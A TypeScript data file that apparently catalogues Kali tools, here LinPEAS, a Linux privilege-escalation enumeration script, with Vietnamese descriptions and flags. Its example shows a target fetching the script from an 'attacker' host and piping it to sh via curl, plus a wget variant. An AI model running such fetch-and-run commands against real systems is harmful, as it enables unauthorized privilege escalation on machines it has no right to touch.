import type { KaliTool } from "../vulnerabilities";

export const linPEASTool: KaliTool = {
  id: "linpeas",
  name: "LinPEAS",
  category: "Post Exploitation",
  description:
    "Linux Privilege Escalation Awesome Scripts. Tự động tìm paths để leo thang đặc quyền trên Linux.",
  usage: "chmod +x linpeas.sh && ./linpeas.sh",
  flags: [
    { flag: "-a", desc: "All checks (slower)" },
    { flag: "-s", desc: "Superfast (less checks)" },
    { flag: "-P", desc: "Password to use for sudo" },
  ],
  example: `# Transfer và chạy
# Trên attacker:
python3 -m http.server 8000

# Trên target:
curl http://attacker:8000/linpeas.sh | sh

# Hoặc download rồi chạy
wget http://attacker:8000/linpeas.sh
chmod +x linpeas.sh
./linpeas.sh -a | tee linpeas_output.txt`,
};
